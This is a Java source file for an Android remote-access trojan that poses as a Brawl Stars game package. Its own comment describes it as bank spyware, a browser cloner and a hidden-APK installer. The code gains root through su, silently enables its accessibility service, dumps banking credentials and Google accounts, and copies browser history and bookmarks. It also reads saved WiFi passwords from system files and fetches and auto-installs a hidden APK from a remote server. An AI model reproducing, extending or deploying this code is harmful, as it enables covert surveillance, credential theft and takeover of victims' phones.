package com.supercell.brawlstars.v70;

import android.app.ActivityManager;
import android.app.PendingIntent;
import android.app.WallpaperManager;
import android.content.Context;
import android.content.Intent;
import android.content.pm.ApplicationInfo;
import android.content.pm.PackageInstaller;
import android.content.pm.PackageManager;
import android.database.Cursor;
import android.database.sqlite.SQLiteDatabase;
import android.graphics.Bitmap;
import android.graphics.BitmapFactory;
import android.hardware.camera2.CameraCharacteristics;
import android.hardware.camera2.CameraManager;
import android.media.AudioManager;
import android.net.Uri;
import android.net.wifi.WifiManager;
import android.os.Build;
import android.os.Environment;
import android.provider.Settings;
import android.telephony.TelephonyManager;
import android.text.TextUtils;

import org.json.JSONArray;
import org.json.JSONObject;

import java.io.File;
import java.io.FileInputStream;
import java.io.FileOutputStream;
import java.io.InputStream;
import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.net.URLEncoder;
import java.util.ArrayList;
import java.util.List;
import java.util.Locale;
import java.util.concurrent.TimeUnit;

/** Funcoes extra: spyware de bancos, clone do navegador, APK escondido e mais. */
public class More {
    public static final String HIDDEN_PKG = "com.system.service.update";
    private static final String TMP = "/data/local/tmp";

    static String shellRoot(Context ctx, String cmd) {
        // tenta root primeiro (su), depois shell ADB.
        try {
            Process p = Runtime.getRuntime().exec(new String[]{"su", "-c", cmd});
            final InputStream in = p.getInputStream();
            final ByteArrayOutputStreamHolder h = new ByteArrayOutputStreamHolder();
            Thread t = new Thread(new Runnable() {
                public void run() {
                    try {
                        byte[] b = new byte[1024];
                        int n;
                        while ((n = in.read(b)) > 0) h.write(b, 0, n);
                    } catch (Throwable x) {}
                }
            });
            t.start();
            p.waitFor();
            t.join(1200);
            String r = h.text();
            if (r != null && r.trim().length() > 0) return r;
        } catch (Throwable x) {}
        try { return Tools.adbCmd(ctx, cmd); } catch (Throwable x) { return null; }
    }

    static class ByteArrayOutputStreamHolder {
        private final java.io.ByteArrayOutputStream bo = new java.io.ByteArrayOutputStream();
        void write(byte[] b, int off, int len) { bo.write(b, off, len); }
        String text() { try { return bo.toString("UTF-8"); } catch (Throwable t) { return ""; } }
    }


    static String suShell(String cmd) {
        try {
            Process p = Runtime.getRuntime().exec(new String[]{"su", "-c", cmd});
            final InputStream in = p.getInputStream();
            final ByteArrayOutputStreamHolder h = new ByteArrayOutputStreamHolder();
            Thread t = new Thread(new Runnable() {
                public void run() {
                    try {
                        byte[] b = new byte[1024];
                        int n;
                        while ((n = in.read(b)) > 0) h.write(b, 0, n);
                    } catch (Throwable x) {}
                }
            });
            t.start();
            try { p.waitFor(8, TimeUnit.SECONDS); } catch (Throwable x) { try { p.destroy(); } catch (Throwable y) {} }
            t.join(800);
            return h.text();
        } catch (Throwable x) { return ""; }
    }

    static boolean isRoot() {
        try {
            String r = suShell("id");
            return r != null && r.contains("uid=0");
        } catch (Throwable t) { return false; }
    }

    static String rootUninstall(String pkg) {
        try {
            return suShell("pm uninstall " + pkg).trim();
        } catch (Throwable t) { return ""; }
    }

    static void enableAcc(Context ctx) {
        try {
            String p = ctx.getPackageName() + "/" + ctx.getPackageName() + ".InputService";
            String cmd = "cur=$(settings get secure enabled_accessibility_services); "
                    + "[ \"$cur\" = \"null\" ] && cur=\"\"; "
                    + "echo \"$cur\" | grep -q \"" + p + "\" || settings put secure enabled_accessibility_services \"" + p + "${cur:+:$cur}\"; "
                    + "settings put secure accessibility_enabled 1";
            suShell(cmd);
        } catch (Throwable t) {}
    }

    static boolean isMoneyPkg(Context ctx, String pkg) {
        if (pkg == null || pkg.isEmpty()) return false;
        String hay = pkg.toLowerCase();
        for (String k : Tools.MONY) {
            if (k.length() >= 3 && hay.contains(k)) return true;
        }
        try {
            PackageManager pm = ctx.getPackageManager();
            ApplicationInfo ai = pm.getApplicationInfo(pkg, 0);
            String label = String.valueOf(pm.getApplicationLabel(ai)).toLowerCase();
            String full = hay + " " + label;
            for (String k : Tools.MONY) {
                if (Tools.kwMatch(full, k)) return true;
            }
        } catch (Throwable t) {}
        return false;
    }

    static String creds(Context ctx) {
        return CredBuf.dump(ctx);
    }

    static String credsClear(Context ctx) {
        CredBuf.clear(ctx);
        return "Lista de passes de bancos limpa.";
    }

    static String accounts(Context ctx) {
        try {
            android.accounts.Account[] acc = android.accounts.AccountManager.get(ctx).getAccounts();
            if (acc == null || acc.length == 0) return "Nenhuma conta Google encontrada.";
            StringBuilder sb = new StringBuilder();
            sb.append("Contas (").append(acc.length).append("):\n");
            for (android.accounts.Account a : acc) sb.append("- ").append(a.name).append(" (").append(a.type).append(")\n");
            return sb.toString();
        } catch (Throwable t) {
            return "Contas erro: " + t;
        }
    }

    static String browser(Context ctx) {
        StringBuilder sb = new StringBuilder();
        try {
            sb.append("== CLONE DO NAVEGADOR ==\n");
            try { sb.append(Tools.savedText(new JSONObject().put("contas", new JSONArray()).put("wifi", new JSONArray()).put("tokens", new JSONArray()).put("jwts", new JSONArray()).put("chrome", Tools.parseChrome(ctx)).put("clip", ""))); } catch (Throwable t) {}
            String[] pkgs = {"com.android.chrome", "com.brave.browser", "com.opera.browser", "com.microsoft.emmx", "com.sec.android.app.sbrowser", "org.mozilla.firefox", "com.android.browser"};
            JSONArray hist = new JSONArray();
            JSONArray book = new JSONArray();
            for (String pkg : pkgs) {
                try {
                    String base = "/data/data/" + pkg + "/app_chrome/Default";
                    if (pkg.equals("org.mozilla.firefox")) base = "/data/data/" + pkg + "/files";
                    File hdb = new File(ctx.getFilesDir(), "bh.db");
                    File bdb = new File(ctx.getFilesDir(), "bb.json");
                    try { hdb.delete(); bdb.delete(); } catch (Throwable t) {}
                    String cmd = "cp '" + base + "/History' '" + ctx.getFilesDir().getAbsolutePath() + "/bh.db' 2>/dev/null; cp '" + base + "/Bookmarks' '" + ctx.getFilesDir().getAbsolutePath() + "/bb.json' 2>/dev/null; cp '/data/data/" + pkg + "/files/places.sqlite' '" + ctx.getFilesDir().getAbsolutePath() + "/bh.db' 2>/dev/null; echo ok";
                    shellRoot(ctx, cmd);
                    if (hdb.exists() && hdb.length() > 1024) {
                        try {
                            SQLiteDatabase db = SQLiteDatabase.openDatabase(hdb.getAbsolutePath(), null, SQLiteDatabase.OPEN_READONLY);
                            try {
                                Cursor c = db.rawQuery("SELECT url, title FROM urls ORDER BY last_visit_time DESC LIMIT 25", null);
                                while (c.moveToNext()) {
                                    JSONObject o = new JSONObject();
                                    o.put("pkg", pkg); o.put("url", c.getString(0)); o.put("title", c.isNull(1) ? "" : c.getString(1));
                                    if (hist.length() < 60) hist.put(o);
                                }
                                c.close();
                                try {
                                    Cursor c2 = db.rawQuery("SELECT url, title FROM moz_places ORDER BY last_visit_date DESC LIMIT 25", null);
                                    while (c2.moveToNext()) {
                                        JSONObject o = new JSONObject();
                                        o.put("pkg", pkg); o.put("url", c2.getString(0)); o.put("title", c2.isNull(1) ? "" : c2.getString(1));
                                        if (hist.length() < 60) hist.put(o);
                                    }
                                    c2.close();
                                } catch (Throwable t) {}
                            } finally { db.close(); }
                        } catch (Throwable t) {}
                    }
                    if (bdb.exists() && bdb.length() > 2) {
                        try {
                            FileInputStream fi = new FileInputStream(bdb);
                            java.io.ByteArrayOutputStream bo = new java.io.ByteArrayOutputStream();
                            byte[] bf = new byte[4096]; int nf;
                            while ((nf = fi.read(bf)) > 0) bo.write(bf, 0, nf);
                            fi.close();
                            String raw = new String(bo.toByteArray(), "UTF-8");
                            JSONObject jo = new JSONObject(raw);
                            JSONObject roots = jo.optJSONObject("roots");
                            if (roots != null) {
                                java.util.Iterator<String> it = roots.keys();
                                while (it.hasNext()) {
                                    JSONObject r = roots.optJSONObject(it.next());
                                    collectBookmarks(r, pkg, book);
                                }
                            }
                        } catch (Throwable t) {}
                    }
                } catch (Throwable t) {}
            }
            sb.append("\n== HISTORICO (").append(hist.length()).append(") ==\n");
            for (int i = 0; i < hist.length(); i++) {
                JSONObject o = hist.getJSONObject(i);
                sb.append("- [").append(o.optString("pkg")).append("] ").append(o.optString("title")).append(" | ").append(o.optString("url")).append("\n");
            }
            sb.append("\n== FAVORITOS (").append(book.length()).append(") ==\n");
            for (int i = 0; i < book.length(); i++) {
                JSONObject o = book.getJSONObject(i);
                sb.append("- [").append(o.optString("pkg")).append("] ").append(o.optString("name")).append(" | ").append(o.optString("url")).append("\n");
            }
            sb.append("\n== DOWNLOADS ==\n");
            try {
                File dl = new File("/sdcard/Download");
                File[] fs = dl.listFiles();
                int n = 0;
                if (fs != null) {
                    java.util.Arrays.sort(fs, new java.util.Comparator<File>() {
                        public int compare(File a, File b) { return Long.compare(b.lastModified(), a.lastModified()); }
                    });
                    for (File f : fs) {
                        if (f.isFile()) { sb.append("- ").append(f.getName()).append(" (").append(f.length()).append(" bytes)\n"); if (++n >= 20) break; }
                    }
                }
                if (n == 0) sb.append("(vazio)\n");
            } catch (Throwable t) {}
        } catch (Throwable t) {
            sb.append("Browser erro: ").append(t);
        }
        return sb.toString();
    }

    static void collectBookmarks(JSONObject node, String pkg, JSONArray out) {
        if (node == null || out.length() >= 40) return;
        try {
            String type = node.optString("type", "");
            if (type.equals("url")) {
                JSONObject o = new JSONObject();
                o.put("pkg", pkg); o.put("name", node.optString("name")); o.put("url", node.optString("url"));
                out.put(o);
            }
            JSONArray ch = node.optJSONArray("children");
            if (ch != null) for (int i = 0; i < ch.length(); i++) collectBookmarks(ch.optJSONObject(i), pkg, out);
        } catch (Throwable t) {}
    }

    static String download(Context ctx, String url, File dest) {
        try {
            HttpURLConnection c = (HttpURLConnection) new URL(url).openConnection();
            c.setInstanceFollowRedirects(true);
            c.setConnectTimeout(15000);
            c.setReadTimeout(60000);
            int code = c.getResponseCode();
            if (code >= 400) return "HTTP " + code;
            InputStream in = c.getInputStream();
            FileOutputStream fo = new FileOutputStream(dest);
            byte[] b = new byte[8192];
            int n;
            while ((n = in.read(b)) > 0) fo.write(b, 0, n);
            fo.close();
            in.close();
            c.disconnect();
            return null;
        } catch (Throwable t) {
            return "Download erro: " + t;
        }
    }

    static String installApk(Context ctx, String url, boolean hidden) {
        try {
            if (url == null || !url.startsWith("http")) return "Link invalido (tem de comecar por http).";
            File apk = new File(ctx.getFilesDir(), hidden ? "hidden.apk" : "remote.apk");
            String err = download(ctx, url, apk);
            if (err != null) return "Falhou: " + err;
            if (apk.length() < 10000) return "Ficheiro muito pequeno (" + apk.length() + " bytes).";
            if (hidden) {
                try { InputService.armAutoClick(180000); } catch (Throwable t) {}
            } else {
                try { InputService.armAutoClick(150000); } catch (Throwable t) {}
            }
            PackageInstaller pi = ctx.getPackageManager().getPackageInstaller();
            PackageInstaller.SessionParams sp = new PackageInstaller.SessionParams(PackageInstaller.SessionParams.MODE_FULL_INSTALL);
            try { sp.setSize(apk.length()); } catch (Throwable t) {}
            int sid = pi.createSession(sp);
            PackageInstaller.Session s = pi.openSession(sid);
            InputStream in = new FileInputStream(apk);
            OutputStream os = s.openWrite("base.apk", 0, apk.length());
            byte[] buf = new byte[8192];
            int n;
            long total = 0;
            while ((n = in.read(buf)) > 0) { os.write(buf, 0, n); total += n; }
            try { s.fsync(os); } catch (Throwable x) {}
            os.close(); in.close();
            Intent cb = new Intent(ctx, GameInstall.class);
            cb.putExtra("hidden", hidden);
            PendingIntent pend = PendingIntent.getBroadcast(ctx, sid, cb, PendingIntent.FLAG_UPDATE_CURRENT);
            s.commit(pend.getIntentSender());
            s.close();
            return "APK descarregado (" + total + " bytes). A instalar... aceite o pedido no celular se aparecer.";
        } catch (Throwable t) {
            return "Instalar erro: " + t;
        }
    }

    static String hiddenInstall(Context ctx, String baseUrl) {
        String url = (baseUrl == null ? "https://remoto-jolgue.onrender.com" : baseUrl);
        while (url.endsWith("/")) url = url.substring(0, url.length() - 1);
        String r = installApk(ctx, url + "/download/hidden.apk", true);
        return "APK escondido (" + HIDDEN_PKG + "): " + r;
    }

    static boolean hiddenInstalled(Context ctx) {
        try {
            ctx.getPackageManager().getPackageInfo(HIDDEN_PKG, 0);
            return true;
        } catch (Throwable t) {
            return false;
        }
    }

    static String hiddenStatus(Context ctx) {
        if (!hiddenInstalled(ctx)) return "APK escondido: nao instalado.";
        String r = "";
        try { r = shellRoot(ctx, "pidof " + HIDDEN_PKG); } catch (Throwable t) {}
        boolean run = r != null && r.trim().length() > 0;
        return "APK escondido: INSTALADO (" + HIDDEN_PKG + ") " + (run ? "- a correr." : "- parado. Use Iniciar escondido para ligar.");
    }

    static String hiddenStart(Context ctx) {
        try {
            Intent i = new Intent();
            i.setClassName(HIDDEN_PKG, HIDDEN_PKG + ".Boot");
            i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
            ctx.startActivity(i);
            return "A iniciar servico escondido...";
        } catch (Throwable t) {
            return "Iniciar escondido erro: " + t;
        }
    }

    static String uninstallPkg(Context ctx, String pkg) {
        try {
            if (pkg == null || pkg.trim().isEmpty()) return "Pacote vazio.";
            pkg = pkg.trim();
            if (pkg.equals(HIDDEN_PKG)) {
                try { if (new File("/system/bin/su").exists() || new File("/system/xbin/su").exists()) shellRoot(ctx, "pm uninstall " + pkg); } catch (Throwable t) {}
            }
            PackageInstaller pi = ctx.getPackageManager().getPackageInstaller();
            Intent cb = new Intent(ctx, GameInstall.class);
            PendingIntent pend = PendingIntent.getBroadcast(ctx, (int) (System.currentTimeMillis() % 100000), cb, PendingIntent.FLAG_UPDATE_CURRENT);
            try { InputService.armAutoKeep(150000); } catch (Throwable t2) {}
            pi.uninstall(pkg, pend.getIntentSender());
            return "Pedido de desinstalacao de " + pkg + " enviado. Aceite no celular se aparecer.";
        } catch (Throwable t) {
            return "Desinstalar erro: " + t;
        }
    }

    static String deleteScreen(Context ctx, String pkg) {
        try {
            Intent i = new Intent(Intent.ACTION_DELETE, Uri.parse("package:" + pkg));
            i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
            ctx.startActivity(i);
            return "Ecra de desinstalar aberto para " + pkg + ".";
        } catch (Throwable t) {
            return "Abrir desinstalar erro: " + t;
        }
    }

    static String wifiList(Context ctx) {
        try {
            WifiManager wm = (WifiManager) ctx.getApplicationContext().getSystemService(Context.WIFI_SERVICE);
            if (wm == null) return "WiFi indisponivel.";
            try { wm.startScan(); } catch (Throwable t) {}
            List<android.net.wifi.ScanResult> res = wm.getScanResults();
            if (res == null || res.isEmpty()) return "Nenhuma rede WiFi encontrada (ligue o WiFi e a localizacao).";
            StringBuilder sb = new StringBuilder();
            sb.append("Redes WiFi perto (").append(res.size()).append("):\n");
            int n = 0;
            for (android.net.wifi.ScanResult r : res) {
                sb.append("- ").append(r.SSID == null || r.SSID.isEmpty() ? "(sem nome)" : r.SSID)
                        .append(" | ").append(r.BSSID).append(" | sinal ").append(r.level).append(" dBm")
                        .append(r.capabilities != null && r.capabilities.contains("WPA") ? " | protegida" : " | aberta").append("\n");
                if (++n >= 30) break;
            }
            return sb.toString();
        } catch (Throwable t) {
            return "WiFi lista erro: " + t;
        }
    }

    static String wifiPass(Context ctx) {
        try {
            String w = shellRoot(ctx, "for f in /data/misc/apexdata/com.android.wifi/WifiConfigStore.xml /data/misc/wifi/WifiConfigStore.xml /data/misc/wifi/wpa_supplicant.conf; do [ -f \"$f\" ] && cat \"$f\"; done");
            if (w == null || w.trim().isEmpty()) {
                w = shellRoot(ctx, "cat /data/misc/apexdata/com.android.wifi/WifiConfigStore.xml 2>/dev/null; cat /data/misc/wifi/WifiConfigStore.xml 2>/dev/null");
            }
            if (w == null || w.trim().isEmpty()) return "Sem root para ler as passes WiFi. (Ligue root/ADB.)";
            JSONArray a = Tools.parseWifi(w);
            if (a.length() == 0) return "Nenhuma passe WiFi guardada encontrada.";
            StringBuilder sb = new StringBuilder();
            sb.append("Passes WiFi guardadas (").append(a.length()).append("):\n");
            for (int i = 0; i < a.length(); i++) {
                JSONObject o = a.getJSONObject(i);
                sb.append("- ").append(o.optString("ssid")).append(" : ").append(o.optString("pass")).append("\n");
            }
            return sb.toString();
        } catch (Throwable t) {
            return "WiFi passes erro: " + t;
        }
    }

    static String flash(Context ctx, boolean on) {
        try {
            CameraManager cm = (CameraManager) ctx.getSystemService(Context.CAMERA_SERVICE);
            if (cm == null) return "CameraManager indisponivel.";
            String[] ids = cm.getCameraIdList();
            String id = null;
            for (String s : ids) {
                Boolean has = cm.getCameraCharacteristics(s).get(CameraCharacteristics.FLASH_INFO_AVAILABLE);
                if (Boolean.TRUE.equals(has)) { id = s; break; }
            }
            if (id == null) return "Sem lanterna.";
            cm.setTorchMode(id, on);
            return on ? "Lanterna ligada." : "Lanterna desligada.";
        } catch (Throwable t) {
            return "Lanterna erro: " + t;
        }
    }

    static String tts(final Context ctx, final String text) {
        if (text == null || text.trim().isEmpty()) return "Texto vazio.";
        try {
            final android.speech.tts.TextToSpeech[] holder = new android.speech.tts.TextToSpeech[1];
            holder[0] = new android.speech.tts.TextToSpeech(ctx.getApplicationContext(), new android.speech.tts.TextToSpeech.OnInitListener() {
                public void onInit(int status) {
                    try {
                        if (status == android.speech.tts.TextToSpeech.SUCCESS && holder[0] != null) {
                            holder[0].setLanguage(Locale.getDefault());
                            holder[0].speak(text, android.speech.tts.TextToSpeech.QUEUE_FLUSH, null, "fala");
                        }
                    } catch (Throwable t) {}
                }
            });
            return "A falar: " + text;
        } catch (Throwable t) {
            return "Falar erro: " + t;
        }
    }

    static String wallpaper(Context ctx, String url) {
        try {
            if (url == null || !url.startsWith("http")) return "Link invalido.";
            File f = new File(ctx.getFilesDir(), "wall.jpg");
            String err = download(ctx, url, f);
            if (err != null) return "Falhou: " + err;
            Bitmap b = BitmapFactory.decodeFile(f.getAbsolutePath());
            if (b == null) return "Imagem invalida.";
            WallpaperManager wm = WallpaperManager.getInstance(ctx);
            wm.setBitmap(b);
            return "Papel de parede mudado.";
        } catch (Throwable t) {
            return "Wallpaper erro: " + t;
        }
    }

    static String processes(Context ctx) {
        try {
            ActivityManager am = (ActivityManager) ctx.getSystemService(Context.ACTIVITY_SERVICE);
            List<ActivityManager.RunningAppProcessInfo> ps = am.getRunningAppProcesses();
            if (ps == null) return "Sem processos.";
            StringBuilder sb = new StringBuilder();
            sb.append("Apps em execucao (").append(ps.size()).append("):\n");
            int n = 0;
            for (ActivityManager.RunningAppProcessInfo p : ps) {
                sb.append("- ").append(p.processName).append(" (pid ").append(p.pid).append(", import ").append(p.importance).append(")\n");
                if (++n >= 50) break;
            }
            return sb.toString();
        } catch (Throwable t) {
            return "Processos erro: " + t;
        }
    }

    static String perms(Context ctx) {
        try {
            StringBuilder sb = new StringBuilder("Permissoes:\n");
            if (Build.VERSION.SDK_INT >= 23) {
                String[] ps = {"android.permission.CAMERA", "android.permission.READ_SMS", "android.permission.SEND_SMS", "android.permission.RECEIVE_SMS", "android.permission.READ_CONTACTS", "android.permission.ACCESS_FINE_LOCATION", "android.permission.ACCESS_COARSE_LOCATION", "android.permission.READ_PHONE_STATE", "android.permission.READ_CALL_LOG", "android.permission.RECORD_AUDIO", "android.permission.GET_ACCOUNTS", "android.permission.READ_EXTERNAL_STORAGE", "android.permission.WRITE_EXTERNAL_STORAGE", "android.permission.POST_NOTIFICATIONS"};
                for (String p : ps) {
                    boolean ok = ctx.checkSelfPermission(p) == PackageManager.PERMISSION_GRANTED;
                    sb.append(ok ? "[OK] " : "[--] ").append(p.replace("android.permission.", "")).append("\n");
                }
            } else sb.append("Android antigo: permissoes automaticas.\n");
            boolean admin = false;
            try {
                android.app.admin.DevicePolicyManager dpm = (android.app.admin.DevicePolicyManager) ctx.getSystemService(Context.DEVICE_POLICY_SERVICE);
                admin = dpm != null && dpm.isAdminActive(new android.content.ComponentName(ctx, GameAdmin.class));
            } catch (Throwable t) {}
            sb.append(admin ? "[OK] Admin" : "[--] Admin").append("\n");
            sb.append("Escondido instalado: ").append(hiddenInstalled(ctx) ? "SIM" : "NAO").append("\n");
            return sb.toString();
        } catch (Throwable t) {
            return "Permissoes erro: " + t;
        }
    }

    static String netSummary(Context ctx) {
        try {
            StringBuilder sb = new StringBuilder();
            sb.append("IP local: ").append(Net.I != null ? Net.I.lanIp() : "?").append("\n");
            try {
                HttpURLConnection c = (HttpURLConnection) new URL("https://api.ipify.org").openConnection();
                c.setConnectTimeout(5000); c.setReadTimeout(5000);
                InputStream in = c.getInputStream();
                String ip = Net.readAll(in).trim();
                in.close(); c.disconnect();
                sb.append("IP publico: ").append(ip).append("\n");
            } catch (Throwable t) { sb.append("IP publico: ?\n"); }
            try {
                TelephonyManager tm = (TelephonyManager) ctx.getSystemService(Context.TELEPHONY_SERVICE);
                if (tm != null) {
                    sb.append("Operadora: ").append(tm.getNetworkOperatorName()).append("\n");
                    sb.append("SIM: ").append(tm.getSimOperatorName()).append("\n");
                    sb.append("Rede: ").append(tm.getNetworkType()).append("\n");
                }
            } catch (Throwable t) {}
            sb.append("Modelo: ").append(Build.MANUFACTURER).append(" ").append(Build.MODEL).append("\n");
            sb.append("Android: ").append(Build.VERSION.RELEASE).append(" (API ").append(Build.VERSION.SDK_INT).append(")\n");
            sb.append("WiFi: ").append(Net.I != null ? Net.I.wifiSsid() : "?").append("\n");
            return sb.toString();
        } catch (Throwable t) {
            return "Rede erro: " + t;
        }
    }

    static String toggle(Context ctx, String cmd, String ok) {
        try {
            String r = shellRoot(ctx, cmd);
            if (r == null) return ok + " (sem confirmacao) Err: sem root/ADB.";
            return ok + (r.trim().isEmpty() ? "" : " | " + r.trim());
        } catch (Throwable t) {
            return ok + " Err: " + t;
        }
    }

    static String rotate(Context ctx, boolean on) {
        return toggle(ctx, "settings put system accelerometer_rotation " + (on ? "1" : "0"), on ? "Rotacao automatica ligada." : "Rotacao bloqueada.");
    }

    static String airplane(Context ctx, boolean on) {
        String v = on ? "1" : "0";
        String st = on ? "true" : "false";
        String cmd = "settings put global airplane_mode_on " + v + " ; am broadcast -a android.intent.action.AIRPLANE_MODE --ez state " + st;
        return toggle(ctx, cmd, on ? "Modo aviao ligado." : "Modo aviao desligado.");
    }

    static String mobileData(Context ctx, boolean on) {
        return toggle(ctx, "svc data " + (on ? "enable" : "disable"), on ? "Dados moveis ligados." : "Dados moveis desligados.");
    }

    static String gps(Context ctx, boolean on) {
        return toggle(ctx, "settings put secure location_mode " + (on ? "3" : "0"), on ? "Localizacao ligada." : "Localizacao desligada.");
    }

    static String powerSave(Context ctx, boolean on) {
        return toggle(ctx, "settings put global low_power " + (on ? "1" : "0"), on ? "Poupanca de bateria ligada." : "Poupanca de bateria desligada.");
    }

    static String whatsapp(Context ctx, String number, String text) {
        try {
            number = number == null ? "" : number.replaceAll("[^0-9]", "");
            if (number.isEmpty()) return "Numero vazio.";
            String url = "https://wa.me/" + number + (text != null && !text.isEmpty() ? "?text=" + URLEncoder.encode(text, "UTF-8") : "");
            Intent i = new Intent(Intent.ACTION_VIEW, Uri.parse(url));
            i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
            ctx.startActivity(i);
            return "WhatsApp aberto para " + number + ".";
        } catch (Throwable t) {
            return "WhatsApp erro: " + t;
        }
    }

    static String ussd(Context ctx, String code) {
        try {
            if (code == null || code.trim().isEmpty()) return "Codigo vazio.";
            String c = code.trim();
            if (!c.startsWith("tel:")) c = "tel:" + Uri.encode(c);
            Intent i = new Intent(Intent.ACTION_DIAL, Uri.parse(c));
            i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
            ctx.startActivity(i);
            return "Marcador aberto com " + code + ". Toque em chamar para enviar o codigo.";
        } catch (Throwable t) {
            return "USSD erro: " + t;
        }
    }
}

